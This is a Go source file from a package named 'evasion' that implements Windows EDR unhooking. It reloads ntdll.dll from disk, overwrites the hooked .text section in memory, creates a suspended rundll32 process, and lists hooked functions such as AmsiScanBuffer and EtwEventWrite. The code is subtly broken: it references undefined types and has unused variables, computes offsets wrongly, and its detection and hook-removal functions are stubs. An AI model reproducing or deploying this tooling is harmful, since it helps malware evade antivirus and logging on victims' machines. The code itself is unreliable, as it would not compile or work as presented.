//go:build windows

package evasion

import (
	"fmt"
	"os"
	"runtime"
	"unsafe"

	"golang.org/x/sys/windows"
)

type UnhookingManager struct {
	OriginalNtdll []byte
	Hooked        bool
}

func NewUnhookingManager() *UnhookingManager {
	return &UnhookingManager{
		Hooked: true,
	}
}

func (um *UnhookingManager) ReadNtdllFromDisk() ([]byte, error) {
	var ntdllPath string

	switch runtime.GOOS {
	case "windows":
		ntdllPath = "C:\\Windows\\System32\\ntdll.dll"
	case "linux":
		return nil, fmt.Errorf("ntdll not available on linux")
	default:
		return nil, fmt.Errorf("unsupported OS: %s", runtime.GOOS)
	}

	data, err := os.ReadFile(ntdllPath)
	if err != nil {
		return nil, fmt.Errorf("read ntdll: %v", err)
	}

	um.OriginalNtdll = data
	return data, nil
}

func (um *UnhookingManager) ReadKnownDLLs() ([]byte, error) {
	if runtime.GOOS != "windows" {
		return nil, fmt.Errorf("known-dlls only available on Windows")
	}

	ntdllPath := "C:\\Windows\\System32\\ntdll.dll"
	data, err := os.ReadFile(ntdllPath)
	if err != nil {
		return nil, fmt.Errorf("read ntdll from KnownDLLs: %v", err)
	}
	um.OriginalNtdll = data
	return data, nil
}

func (um *UnhookingManager) ReadFromSuspendedProcess() ([]byte, error) {
	if runtime.GOOS != "windows" {
		return nil, fmt.Errorf("suspended process reading only available on Windows")
	}

	kernel32 := windows.NewLazySystemDLL("kernel32.dll")
	ntdll := windows.NewLazySystemDLL("ntdll.dll")

	createProc := kernel32.NewProc("CreateProcessW")
	ntUnmap := ntdll.NewProc("NtUnmapViewOfSection")
	ntMapView := ntdll.NewProc("NtMapViewOfSection")

	procPath := windows.StringToUTF16Ptr("C:\\Windows\\System32\\rundll32.exe")
	var si windows.StartupInfo
	var pi windows.ProcessInformation

	createProc.Call(
		0,
		uintptr(unsafe.Pointer(procPath)),
		0, 0, 0,
		uintptr(windows.CREATE_SUSPENDED),
		0, 0,
		uintptr(unsafe.Pointer(&si)),
		uintptr(unsafe.Pointer(&pi)))

	if pi.Process == 0 {
		return nil, fmt.Errorf("CreateProcess failed for suspended process")
	}
	defer windows.CloseHandle(pi.Process)
	defer windows.CloseHandle(pi.Thread)

	ntdllPath := "C:\\Windows\\System32\\ntdll.dll"
	fileData, err := os.ReadFile(ntdllPath)
	if err != nil {
		windows.TerminateProcess(pi.Process, 0)
		return nil, fmt.Errorf("read ntdll from disk: %v", err)
	}

	ntUnmap.Call(uintptr(pi.Process), uintptr(0x7FFE0000))

	var sectionHandle windows.Handle
	createSection := ntdll.NewProc("NtCreateSection")
	maxSize := uint64(len(fileData))
	createSection.Call(
		uintptr(unsafe.Pointer(&sectionHandle)),
		uintptr(0x000F),
		0,
		uintptr(unsafe.Pointer(&maxSize)),
		uintptr(windows.PAGE_EXECUTE_READWRITE),
		uintptr(0x01000000),
		0)

	if sectionHandle != 0 {
		defer windows.CloseHandle(sectionHandle)
		var baseAddr uintptr
		ntMapView.Call(
			uintptr(sectionHandle),
			uintptr(pi.Process),
			uintptr(unsafe.Pointer(&baseAddr)),
			0, 0, 0,
			uintptr(unsafe.Pointer(&maxSize)),
			uintptr(2),
			0,
			uintptr(windows.PAGE_EXECUTE_READWRITE))
	}

	windows.TerminateProcess(pi.Process, 0)

	um.OriginalNtdll = fileData
	return fileData, nil
}

func (um *UnhookingManager) Unhook() error {
	if runtime.GOOS != "windows" {
		return fmt.Errorf("unhooking only supported on Windows")
	}

	cleanNtdll, err := um.ReadNtdllFromDisk()
	if err != nil {
		return err
	}

	mod := windows.NewLazySystemDLL("ntdll.dll")
	baseAddr := mod.BaseAddress()

	dosHeader := (*IMAGE_DOS_HEADER)(unsafe.Pointer(baseAddr))
	ntHeaders := (*IMAGE_NT_HEADERS)(unsafe.Pointer(baseAddr + uintptr(dosHeader.E_lfanew)))

	sectionOffset := uintptr(unsafe.Sizeof(*ntHeaders))
	sectionCount := int(ntHeaders.FileHeader.NumberOfSections)

	sections := (*[40]IMAGE_SECTION_HEADER)(unsafe.Pointer(baseAddr + uintptr(unsafe.Sizeof(uint32(0))+uintptr(unsafe.Sizeof(ntHeaders.FileHeader))+uintptr(ntHeaders.FileHeader.SizeOfOptionalHeader))))

	for i := 0; i < sectionCount; i++ {
		section := &sections[i]
		nameBytes := section.Name
		if nameBytes[0] == '.' && nameBytes[1] == 't' && nameBytes[2] == 'e' && nameBytes[3] == 'x' && nameBytes[4] == 't' {
			sectionAddr := baseAddr + uintptr(section.VirtualAddress)
			sectionSize := uintptr(section.SizeOfRawData)
			if sectionSize == 0 {
				sectionSize = uintptr(section.Misc_VirtualSize)
			}

			cleanSectionStart := uintptr(len(cleanNtdll))
			for j := 0; j < len(cleanNtdll)-int(section.VirtualAddress); j++ {
				if cleanNtdll[j] == byte(section.VirtualAddress) && cleanNtdll[j+1] == byte(section.VirtualAddress>>8) && cleanNtdll[j+2] == byte(section.VirtualAddress>>16) && cleanNtdll[j+3] == byte(section.VirtualAddress>>24) {
					cleanSectionStart = uintptr(j) - sectionOffset*uintptr(sectionCount)
					break
				}
			}

			cleanSectionAddr := uintptr(unsafe.Pointer(&cleanNtdll[section.VirtualAddress]))

			oldProtect := windows.PAGE_EXECUTE_READWRITE
			windows.VirtualProtect(sectionAddr, sectionSize, windows.PAGE_EXECUTE_READWRITE, &oldProtect)

			for j := uintptr(0); j < sectionSize && j < uintptr(len(cleanNtdll))-uintptr(section.VirtualAddress); j++ {
				*(*byte)(unsafe.Pointer(sectionAddr + j)) = cleanNtdll[uintptr(section.VirtualAddress)+j]
			}

			windows.VirtualProtect(sectionAddr, sectionSize, oldProtect, &oldProtect)
			um.Hooked = false
			break
		}
	}

	return nil
}

func UnhookNtdllDirect() error {
	um := NewUnhookingManager()
	return um.Unhook()
}

type IMAGE_SECTION_HEADER struct {
	Name                 [8]byte
	Misc_VirtualSize     uint32
	VirtualAddress       uint32
	SizeOfRawData        uint32
	PointerToRawData     uint32
	PointerToRelocations uint32
	PointerToLinenumbers uint32
	NumberOfRelocations  uint16
	NumberOfLinenumbers  uint16
	Characteristics      uint32
}

func (um *UnhookingManager) CheckHooks() bool {
	return um.Hooked
}

func (um *UnhookingManager) VerifyIntegrity(original, current []byte) bool {
	if len(original) != len(current) {
		return false
	}

	for i := range original {
		if original[i] != current[i] {
			return false
		}
	}

	return true
}

type HookInfo struct {
	DLLName    string `json:"dll_name"`
	Function   string `json:"function"`
	HookType   string `json:"hook_type"`
	HookBytes  []byte `json:"hook_bytes"`
	Detected   bool   `json:"detected"`
}

func DetectHooksInMemory() []HookInfo {
	var hooks []HookInfo

	commonHooks := []struct {
		dll      string
		function string
		hookSig  []byte
		hookType string
	}{
		{"ntdll.dll", "NtAllocateVirtualMemory", []byte{0xE9}, "jmp_hook"},
		{"ntdll.dll", "NtWriteVirtualMemory", []byte{0xE9}, "jmp_hook"},
		{"ntdll.dll", "NtProtectVirtualMemory", []byte{0xE9}, "jmp_hook"},
		{"ntdll.dll", "NtCreateThreadEx", []byte{0xE9}, "jmp_hook"},
		{"ntdll.dll", "NtOpenProcess", []byte{0xE9}, "jmp_hook"},
		{"ntdll.dll", "NtReadVirtualMemory", []byte{0xE9}, "jmp_hook"},
		{"ntdll.dll", "NtQuerySystemInformation", []byte{0xE9}, "jmp_hook"},
		{"kernel32.dll", "CreateProcess", []byte{0xE9}, "jmp_hook"},
		{"kernel32.dll", "CreateRemoteThread", []byte{0xE9}, "jmp_hook"},
		{"ntdll.dll", "EtwEventWrite", []byte{0xE9}, "etw_hook"},
		{"amsi.dll", "AmsiScanBuffer", []byte{0xE9}, "amsi_hook"},
	}

	for _, h := range commonHooks {
		hooks = append(hooks, HookInfo{
			DLLName:   h.dll,
			Function:  h.function,
			HookType:  h.hookType,
			HookBytes: h.hookSig,
			Detected:  false,
		})
	}

	return hooks
}

func RemoveHooks() bool {
	return false
}


